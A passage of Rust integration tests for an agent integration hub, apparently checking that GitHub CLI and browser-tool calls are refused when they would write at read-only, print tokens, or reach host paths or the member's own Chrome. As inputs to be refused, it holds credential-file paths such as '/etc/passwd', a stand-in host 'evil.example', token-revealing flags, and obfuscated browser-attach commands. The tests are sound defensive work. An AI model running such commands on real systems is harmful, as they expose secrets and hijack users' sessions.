    for read in [&["pr", "list"][..], &["auth", "status"], &["run", "view", "42", "--log-failed"], &["api", "user"], &["api", "repos/o/r/pulls?state=closed", "--paginate", "--jq", ".[].number"]] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "profile": "work", "args": read })).await;
        let order = w.studio_runs_for(&call, "ok\n").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(read)), "{read:?}: {:?}", order.op);
        assert_eq!(w.result(&call).await.error, None, "{read:?} runs at read-only");
    }
    for write in [&["pr", "create", "--title", "x"][..], &["issue", "close", "7"], &["secret", "set", "TOKEN"], &["repo", "delete", "o/r", "--yes"]] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "work", "args": write })).await;
        assert!(why.contains("read-only"), "{write:?}: {why}");
    }
    for (write, flag) in [
        (&["api", "-X", "DELETE", "/repos/o/r"][..], "-X"),
        (&["api", "/repos/o/r", "-iXDELETE"], "-X"),
        (&["api", "/repos/o/r", "--method=PATCH"], "--method"),
        (&["api", "/repos/o/r/issues", "-f", "title=x"], "-f"),
        (&["api", "/repos/o/r/issues", "-Ftitle=x"], "-F"),
        (&["api", "graphql", "--input", "-"], "--input"),
    ] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "work", "args": write })).await;
        assert!(why.contains(&format!("the flag `{flag}` is blocked for `api`")), "{write:?}: {why}");
    }

    // A revoked machine is never sent a run.
    w.grant("github", "standard");
    w.client.done("node.revoke", json!({ "node": studio }));
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "work", "args": ["pr", "list"] })).await.contains("no longer paired"));
    let _ = (&w.hub, &w.laptop_id);
}

/// GitHub's full remote access (`itm_01MA5HV4QB0NPHNV49QK9ZZG4N`), on a
/// studio that pipes a run's input: a call's `stdin` goes whole and only
/// as given; `gh api /...` names its endpoint from the root and a flag's
/// value is never touched, so a host path stays refused; `output_kb` goes
/// to 1024; `auth status` runs, its token never printed.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn github_pipes_input_names_endpoints_from_the_root_and_returns_long_output() {
    let mut w = World::open("integrations-github-full", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();

    // Its input, whole, beside the words that read it.
    let query = "{\"query\":\"{ viewer { login } }\"}";
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "graphql", "--input", "-"], "stdin": query })).await;
    let order = w.studio_runs_for(&call, "{\"data\":{}}").await;
    let IntegrationOp::Exec { run, stdin, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((run.argv.clone(), stdin.as_deref()), (words(&["api", "graphql", "--input", "-"]), Some(query)));
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    assert!(!result.content.contains("viewer"), "the input is never said back: {}", result.content);
    // `null` is none; anything but text, or more than 512 KiB, is refused
    // before any machine is asked, by its size alone.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "stdin": null })).await;
    let order = w.studio_runs_for(&call, "").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { stdin: None, .. }), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["gist", "create", "-"], "stdin": ["a"] })).await.contains("`stdin` is text"));
    let big = "SECRETBODY".repeat(512 * 1024 / 10 + 1);
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "create", "--body-file", "-"], "stdin": big })).await;
    assert!(why.contains("at most 512 KiB") && !why.contains("SECRETBODY"), "{why}");

    // An endpoint from the root, read as gh reads it; a flag's value never
    // changed.
    for (asked, sent) in [
        (&["api", "/user"][..], &["api", "user"][..]),
        (&["api", "-X", "PATCH", "/repos/o/r", "-f", "description=x"][..], &["api", "-X", "PATCH", "repos/o/r", "-f", "description=x"][..]),
        (&["api", "--paginate", "--jq", ".[].name", "/user/repos"], &["api", "--paginate", "--jq", ".[].name", "user/repos"]),
        (&["api", "--", "/user"][..], &["api", "--", "user"][..]),
    ] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": asked })).await;
        let order = w.studio_runs_for(&call, "{}").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(sent)), "{asked:?}: {:?}", order.op);
        assert_eq!(w.result(&call).await.error, None, "{asked:?}");
    }
    // What still names a host path is refused before any machine is asked.
    for (asked, word) in [
        (&["api", "--input", "/etc/passwd", "/user"][..], "/etc/passwd"),
        (&["api", "-F", "x=@/etc/passwd", "/user"][..], "x=@/etc/passwd"),
        (&["api", "/../etc/passwd"][..], "/../etc/passwd"),
        (&["api", "//evil.example/x"][..], "//evil.example/x"),
        (&["api", "/~root"][..], "/~root"),
        (&["api", "/$HOME"][..], "/$HOME"),
        (&["release", "upload", "v1", "/etc/passwd"][..], "/etc/passwd"),
    ] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": asked })).await;
        assert!(why.contains(&format!("`{word}` names a path outside this run's own folder")), "{asked:?}: {why}");
    }

    // Up to 1024 KiB a stream when asked; more is held to it. All of it
    // given: nothing is said of seeing more.
    for (kb, bytes) in [(1024, 1024 * 1024), (4096, 1024 * 1024), (300, 300 * 1024)] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "view", "42", "--log-failed"], "output_kb": kb })).await;
        let order = w.studio_runs_for(&call, "log").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { max_output_bytes, .. } if *max_output_bytes == bytes), "{kb}: {:?}", order.op);
        let result = w.result(&call).await;
        assert_eq!(result.error, None);
        let answer: Value = serde_json::from_str(&result.content).unwrap();
        assert!(answer["truncated"] == false && answer.get("note").is_none(), "{kb}: {answer}");
    }
    // Cut: the answer names `output_kb`, which a worker is not shown, until
    // it was asked for all there is.
    for (asked, names_it) in [(json!({}), true), (json!({ "output_kb": 1024 }), false)] {
        let mut args = json!({ "integration": "github", "args": ["run", "view", "42", "--log-failed"] });
        args.as_object_mut().unwrap().extend(asked.as_object().unwrap().clone());
        let call = w.call(EXEC_TOOL, args).await;
        let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
        let ran = IntegrationRunOutput { exit_code: Some(0), stdout: "log".into(), truncated: true, ..IntegrationRunOutput::default() };
        w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
        let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        let note = answer["note"].as_str().unwrap_or_else(|| panic!("{answer}"));
        assert!(answer["truncated"] == true && answer["stdout"] == "log" && note.contains("narrower"), "{answer}");
        assert_eq!(note.contains("`output_kb` (up to 1024)"), names_it, "{note}");
    }

    // Who is signed in, and the token's scopes; never the token.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["auth", "status", "--hostname", "github.com"] })).await;
    let order = w.studio_runs_for(&call, "Logged in to github.com account octo\n").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(&["auth", "status", "--hostname", "github.com"])));
    assert_eq!(w.result(&call).await.error, None);
    for shown in [&["auth", "status", "-t"][..], &["auth", "status", "--show-token"], &["auth", "status", "-at"], &["auth", "status", "--show-token=true"]] {
        assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": shown })).await.contains("blocked"), "{shown:?}");
    }
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["auth", "token"] })).await.contains("blocked"));
    // Step 3 P2-1: refused before any machine is asked, under either name.
    for logs in [&["codespace", "logs"][..], &["cs", "logs"], &["cs", "logs", "-c", "monalisa-x"]] {
        assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": logs })).await.contains("blocked"), "{logs:?}");
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// `itm_01MAAXY6A78JFG9HK51WGEKPFJ`: `gh pr create` spawns `git` whatever
/// it is given, and `git` stays blocked on a call from elsewhere. Such a
/// call is refused on the hub, no machine asked, with the way that works
/// (`gh api ... /pulls --input -`); its help still runs. One that spawned
/// `git` only at run time comes back as it ran, with that way beside it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_proxied_github_call_that_spawns_git_is_told_the_way_that_works() {
    let mut w = World::open("integrations-github-git", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();

    // Refused before the round trip, every word of the call's own given.
    let create = ["pr", "create", "--repo", "o/r", "--base", "main", "--head", "feat", "--title", "t", "--body-file", "-"];
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": create, "stdin": "body" })).await;
    assert!(why.contains("`gh pr create` spawns `git`") && why.contains("gh api -X POST repos/OWNER/REPO/pulls --input -"), "{why}");
    for clones in [&["pr", "checkout", "7", "--repo", "o/r"][..], &["repo", "clone", "o/r"]] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": clones })).await;
        assert!(why.contains("spawns `git`") && why.contains("`git_fetch`, `branch_publish`, `branch_push`"), "{clones:?}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "no machine is asked");

    // Its help is printed, never run with `git`: sent as asked.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "create", "--help"] })).await;
    let order = w.studio_runs_for(&call, "Create a pull request on GitHub.\n").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.argv == words(&["pr", "create", "--help"])), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);

    // `git` refused at run time: the run's own answer, untouched, and the
    // way that works beside it.
    let stderr = "failed to run git: fork/exec /usr/bin/git: operation not permitted\n";
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["repo", "sync"] })).await;
    let ran = IntegrationRunOutput { exit_code: Some(1), stdout: String::new(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: stderr.into(), truncated: false, duration_ms: 9, live_view_url: None };
    let order = w.studio_answers(IntegrationResult::Ran(ran)).await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(&["repo", "sync"])), "{:?}", order.op);
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!((answer["exit_code"].as_i64(), answer["stderr"].as_str(), answer["stdout"].as_str()), (Some(1), Some(stderr), Some("")), "{answer}");
    let hint = answer["hint"].as_str().unwrap_or_else(|| panic!("a hint: {answer}"));
    assert!(hint.contains("gh api -X POST repos/OWNER/REPO/pulls --input -") && hint.contains("--repo OWNER/REPO") && hint.contains("`git_fetch`, `branch_publish`, `branch_push`"), "{hint}");

    // Any other failure is said as it was, with nothing beside it.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["repo", "view", "o/r"] })).await;
    let ran = IntegrationRunOutput { exit_code: Some(1), stdout: String::new(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: "GraphQL: Could not resolve to a Repository\n".into(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio_answers(IntegrationResult::Ran(ran)).await;
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer.get("hint").is_none(), "{answer}");
    let _ = (&w.hub, &w.laptop_id);
}

/// On the machine that keeps it, `gh` reaches that machine's own `git`:
/// `pr create` is sent to it as asked, and a failure is said as it was.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_local_github_pr_create_reaches_its_own_machine() {
    let mut w = World::open("integrations-github-git-local", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::LaptopHosts).await;
    let laptop = w.laptop_id.clone();
    w.connect("github", &laptop, Some(("Work", "work")), "standard").unwrap();
    let asked = ["pr", "create", "--repo", "o/r", "--base", "main", "--head", "feat", "--title", "t", "--body", "b"];
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": asked })).await;
    let order = tokio::time::timeout(QUICK, w.laptop.until("the laptop's order", order_of)).await.expect("the laptop is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if !run.proxied && run.argv == words(&asked)), "{:?}", order.op);
    let stderr = "failed to run git: fork/exec /usr/bin/git: operation not permitted\n";
    let ran = IntegrationRunOutput { exit_code: Some(1), stdout: String::new(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: stderr.into(), truncated: false, duration_ms: 9, live_view_url: None };
    w.laptop.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!((answer["exit_code"].as_i64(), answer["stderr"].as_str()), (Some(1), Some(stderr)), "{answer}");
    assert!(answer.get("hint").is_none(), "a run on its own machine is never told its git is blocked: {answer}");
    let _ = &w.hub;
}

/// Fix Wave L7-A: on its own machine Bruno starts in the thread's folder, or
/// in the one inside it the call names; a folder that climbs out never leaves
/// the hub, one a tool is not audited for is refused, and an older machine is
/// told to update where one was named, else runs as it always has.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tool_that_works_on_files_starts_in_its_threads_folder_on_its_own_machine() {
    let mut features = vec![INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let ran = |order: &IntegrationOrder| NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(IntegrationRunOutput { exit_code: Some(0), stdout: "ok\n".into(), ..IntegrationRunOutput::default() }) });
    // The test hub's own few hold none that works on files.
    let whole = |hub: &mut HubProcess, plugins: &Path, _: &str| {
        every_bundled(plugins);
        hub.stop();
        hub.start_again();
    };
    let mut old = World::open_with("integrations-run-folder-old", &features, Runs::LaptopHosts, whole).await;
    let laptop = old.laptop_id.clone();
    old.connect("bruno", &laptop, None, "standard");
    let why = old.refused(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"], "folder": "api" })).await;
    assert!(why.contains("nothing was run") && why.contains("update pill.dev on that machine"), "{why}");
    let call = old.call(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"] })).await;
    let order = tokio::time::timeout(QUICK, old.laptop.until("the laptop's order", order_of)).await.expect("the laptop is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.run_folder.is_none()), "never sent what it would drop: {:?}", order.op);
    old.laptop.send(&ran(&order)).await;
    let answer: Value = serde_json::from_str(&old.result(&call).await.content).unwrap();
    assert!(answer["hint"].as_str().is_some_and(|hint| hint.contains("empty folder")), "{answer}");
    drop(old);

    features.push(INTEGRATION_RUN_FOLDER_FEATURE);
    let mut w = World::open_with("integrations-run-folder", &features, Runs::LaptopHosts, whole).await;
    let laptop = w.laptop_id.clone();
    w.connect("bruno", &laptop, None, "standard");
    w.connect("github", &laptop, Some(("Work", "work")), "standard").unwrap();
    for within in [None, Some("api/users")] {
        let mut args = json!({ "integration": "bruno", "args": ["run"] });
        if let Some(within) = within {
            args["folder"] = json!(within);
        }
        let call = w.call(EXEC_TOOL, args).await;
        let order = tokio::time::timeout(QUICK, w.laptop.until("the laptop's order", order_of)).await.expect("the laptop is asked");
        let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
        // This thread was given no folder: its machine knows the one it made.
        assert_eq!((run.proxied, run.run_folder.clone()), (false, Some(RunFolder::Thread { thread: w.thread.clone(), root: None, within: within.map(str::to_owned) })));
        w.laptop.send(&ran(&order)).await;
        let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        assert!(answer.get("hint").is_none(), "{answer}");
    }
    for (integration, folder, says) in [("bruno", "../other", "`..`"), ("bruno", "/etc", "absolute"), ("github", "api", "full paths")] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": integration, "args": ["pr", "list"], "folder": folder })).await;
        assert!(why.contains(says), "{integration} {folder}: {why}");
    }
    // One that starts among the thread's files is never given any beside.
    for (folder, says) in [(Value::Null, "runtime.allow_input_files"), (json!("api"), "`folder` or `input_files`, never both")] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"], "folder": folder, "input_files": ["api"] })).await;
        assert!(why.contains(says), "{folder}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.laptop.until("an order", order_of)).await.is_err(), "refused before the machine is asked");
}

/// Fix Wave L7-A: a call from another machine is never given a folder of the
/// thread's, which is not there: MLflow keeps its store with its profile,
/// Bruno is told it had none, and Web Browser says why no browser started. On a
/// hub told to leave held browsers out, Web Browser's call goes as it always
/// did, whatever its machine can hold.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_call_from_elsewhere_keeps_its_store_and_is_told_what_it_cannot_do() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUN_FOLDER_FEATURE, pill_proto::integrations_exec::INTEGRATION_REMOTE_BROWSER_FEATURE];
    let mut w = World::open_with("integrations-run-folder-elsewhere", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.set_env("PILL_HUB_FEATURES", &format!("-{}", pill_proto::integrations_exec::REMOTE_BROWSER_PRODUCT_FEATURE));
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    for tool in ["mlflow", "bruno", "agent-browser"] {
        w.connect(tool, &studio, None, "standard");
    }
    let call = w.call(EXEC_TOOL, json!({ "integration": "mlflow", "args": ["experiments", "create", "-n", "x"] })).await;
    let order = w.studio_runs("Created\n").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.run_folder == Some(RunFolder::Profile)), "{:?}", order.op);
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer.get("hint").is_none(), "{answer}");

    let call = w.call(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"] })).await;
    let order = w.studio_runs("").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.run_folder.is_none()), "{:?}", order.op);
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer["hint"].as_str().is_some_and(|hint| hint.contains("another machine") && hint.contains("`stdin`")), "{answer}");
    let why = w.refused(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"], "folder": "api" })).await;
    assert!(why.contains("runs on another machine"), "{why}");

    // What it says on macOS past its socket folder, and the first of all.
    for stderr in ["✗ Daemon process exited during startup with no error output.", "✗ Failed to create socket directory: File exists (os error 17)", "✗ Auto-launch failed: Failed to launch Chrome"] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["open", "https://example.com"] })).await;
        let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
        let ended = IntegrationRunOutput { exit_code: Some(1), stderr: stderr.into(), ..IntegrationRunOutput::default() };
        w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ended) })).await;
        let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && !run.remote_browser), "{:?}", order.op);
        assert_eq!((answer["exit_code"].as_i64(), answer["stderr"].as_str()), (Some(1), Some(stderr)), "its own words, as they were");
        assert!(answer["hint"].as_str().is_some_and(|hint| hint.contains("only for threads on its own machine")), "{answer}");
    }
}

/// On a hub that offers it, a machine that does not say it holds a browser for
/// a call from elsewhere (an older one, Windows, a Linux kernel that cannot) is
/// never sent one; a cloud browser's call goes as it always did, and so does one
/// sure to open no browser, held as any other call from elsewhere is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_that_holds_no_browser_is_never_sent_a_call_for_one() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open_with("integrations-no-held-browser", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.set_env("PILL_HUB_FEATURES", pill_proto::integrations_exec::REMOTE_BROWSER_PRODUCT_FEATURE);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("agent-browser", &studio, None, "standard");
    let why = w.refused(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["open", "https://example.com"] })).await;
    assert!(why.contains("cannot open a browser for another machine or a sandbox") && why.contains("Update it"), "{why}");

    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["-p", "browser-use", "open", "https://example.com"] })).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && !run.remote_browser), "{:?}", order.op);
    let ended = IntegrationRunOutput { exit_code: Some(1), stderr: "✗ Daemon process exited during startup with no error output.".into(), ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ended) })).await;
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer["hint"].as_str().is_some_and(|hint| hint.contains("cloud browser only for threads on its own machine")), "{answer}");

    for argv in [&["skills", "get", "core"][..], &["--json", "skills", "list"], &["--version"], &["open", "--help"]] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": argv })).await;
        let order = w.studio_runs_for(&call, "said\n").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && !run.remote_browser && run.argv == words(argv)), "{argv:?}: {:?}", order.op);
        let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
        assert_eq!((answer["exit_code"].as_i64(), answer["stdout"].as_str()), (Some(0), Some("said\n")), "{argv:?}: {answer}");
    }
    // One that fails is told nothing of browsers, whatever it was asked for.
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["skills", "get", "launch"] })).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    let ended = IntegrationRunOutput { exit_code: Some(1), stderr: "✗ Skill not found: launch.".into(), ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ended) })).await;
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer["exit_code"] == 1 && !answer["hint"].as_str().is_some_and(|hint| hint.contains("browser")), "{answer}");

    // Whatever is not sure to is still a browser's, and so is any `batch`.
    for (argv, stdin) in [
        (&["get", "url"][..], None),
        (&["session", "list"], None),
        (&["nothing-known"], None),
        (&["skills", "install", "x"], None),
        (&["--session", "a", "skills", "get", "core"], None),
        (&["open", "https://example.com", "--user-agent", "--help"], None),
        (&["open", "--", "--version"], None),
        (&["batch", "skills get core"], None),
        (&["batch", "skills get core", "open https://example.com"], None),
        (&["batch", "--help"], None),
        (&["batch"], Some(r#"[["skills", "get", "core"]]"#)),
        (&["batch"], Some(r#"[["open", "https://example.com"]]"#)),
    ] {
        let mut args = json!({ "integration": "agent-browser", "args": argv });
        if let Some(stdin) = stdin {
            args["stdin"] = json!(stdin);
        }
        let why = w.refused(EXEC_TOOL, args).await;
        assert!(why.contains("cannot open a browser for another machine or a sandbox"), "{argv:?} {stdin:?}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "refused before the machine is asked");
}

/// What reaches the member's own Chrome (`itm_01MAWCPG9TY5EHDT06M4WRKTX1`),
/// each with the name its refusal says.
const TO_THE_MEMBERS_CHROME: &[(&[&str], &str)] = &[
    (&["--profile", "Default", "open", "https://example.com"], "--profile"),
    (&["open", "https://example.com", "--profile", "/home/m/.config/google-chrome"], "--profile"),
    (&["open", "https://example.com", "--PROFILE=Default"], "--profile"),
    (&["-p", "browser-use", "--profile", "Default", "open", "https://example.com"], "--profile"),
    (&["--profile", "Default", "batch", "open https://example.com"], "--profile"),
    (&["--config", "/tmp/c.json", "open", "https://example.com"], "--config"),
    (&["--args", "--user-data-dir=/home/m/.config/google-chrome", "open", "https://example.com"], "--args"),
    (&["--executable-path", "/tmp/chrome.sh", "open", "https://example.com"], "--executable-path"),
    (&["--cdp", "9222", "snapshot"], "--cdp"),
    (&["--cdp-headers", "{}", "snapshot"], "--cdp-headers"),
    (&["snapshot", "--", "--auto-connect"], "--auto-connect"),
    (&["--auto-connect", "snapshot"], "--auto-connect"),
    (&["connect", "9222"], "connect"),
    (&["--session", "a", "connect", "9222"], "connect"),
    (&["profiles", "--json"], "profiles"),
    (&["mcp", "call", "agent_browser_connect", "{\"target\":\"9222\"}"], "mcp"),
];

/// The same by `batch`, in its words or piped to it, with what the refusal
/// says: what a machine from before the node read them would have run.
const BATCHED_TO_THE_MEMBERS_CHROME: &[(&[&str], Option<&str>, &str)] = &[
    (&["batch", "connect 9222"], None, "`connect`"),
    (&["batch", "open https://example.com", "'con'nect 9222"], None, "`connect`"),
    (&["-p", "browser-use", "batch", "connect 9222"], None, "`connect`"),
    (&["batch"], Some(r#"[["connect", "9222"]]"#), "`connect`"),
    (&["batch", "--bail", "get url"], Some(r#"[["open", "https://example.com"], ["connect", "9222"]]"#), "`connect`"),
    (&["batch", "open https://example.com --profile Default"], None, "`--profile`"),
    (&["batch", "batch 'connect 9222'"], None, "`batch`"),
    (&["batch"], Some(r#"[["batch", "connect 9222"]]"#), "`batch`"),
    (&["BATCH", "connect 9222"], None, "`connect`"),
    (&["batch"], Some("connect 9222"), "a list of lists of words"),
    (&["batch"], Some(r#"["connect 9222"]"#), "a list of lists of words"),
];

/// Web Browser starts with none of the member's sign-ins, so the hub plans no
/// run, at Standard or at Admin, that copies, opens, lists or attaches to
/// their own Chrome; everyday calls and a cloud browser's are planned as ever.
#[test]
fn web_browser_is_never_planned_onto_the_members_own_chrome() {
    use pill_hub::integrations::plan_run_for_tier;
    let catalog = Catalog::load(&plugins());
    let entry = catalog.get("agent-browser").unwrap();
    for tier in [CapabilityTier::Standard, CapabilityTier::Admin] {
        for (argv, said) in TO_THE_MEMBERS_CHROME {
            let why = plan_run_for_tier(entry, "default", tier, &words(argv)).unwrap_err();
            assert!(why.contains(&format!("`{said}`")), "{argv:?} at {tier:?}: {why}");
        }
        for argv in [
            &["open", "https://example.com"][..], &["snapshot", "-i"], &["click", "@e3"], &["fill", "@e1", "Connect"], &["wait", "#q", "--state", "visible"], &["screenshot", "a.png"], &["eval", "document.title"],
            &["--session", "a", "--restore", "open", "https://example.com"], &["--headed", "open", "https://example.com"], &["-p", "browser-use", "--session", "two", "snapshot"], &["install"], &["skills", "get", "core"], &["batch", "open https://example.com", "snapshot"],
        ] {
            let planned = plan_run_for_tier(entry, "default", tier, &words(argv)).unwrap_or_else(|why| panic!("{argv:?} at {tier:?}: {why}"));
            assert_eq!(planned.argv, words(argv), "{tier:?}");
        }
    }
}

/// The same through the hub, whichever machine keeps it: refused before any
/// machine is asked, and an everyday call still reaches the one it runs on.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn web_browser_is_refused_the_members_own_chrome_before_any_machine_is_asked() {
    // Piped to as well: a machine that does not say it reads what is, is sent none.
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, pill_proto::integrations_exec::INTEGRATION_REMOTE_BROWSER_FEATURE];
    for (name, runs) in [("integrations-own-chrome-here", Runs::LaptopHosts), ("integrations-own-chrome-elsewhere", Runs::Laptop)] {
        let mut w = World::open_with(name, &features, runs, |hub, plugins, _studio| {
            every_bundled(plugins);
            hub.set_env("PILL_HUB_FEATURES", pill_proto::integrations_exec::REMOTE_BROWSER_PRODUCT_FEATURE);
            hub.stop();
            hub.start_again();
        })
        .await;
        let here = runs == Runs::LaptopHosts;
        let host = if here { w.laptop_id.clone() } else { w.studio_id.clone() };
        w.connect("agent-browser", &host, None, "standard");
        for tier in ["standard", "admin"] {
            w.grant("agent-browser", tier);
            for (argv, said) in TO_THE_MEMBERS_CHROME {
                let why = w.refused(EXEC_TOOL, json!({ "integration": "agent-browser", "args": argv })).await;
                assert!(why.contains(&format!("`{said}`")), "{name}: {argv:?} at {tier}: {why}");
            }
            for (argv, stdin, said) in BATCHED_TO_THE_MEMBERS_CHROME {
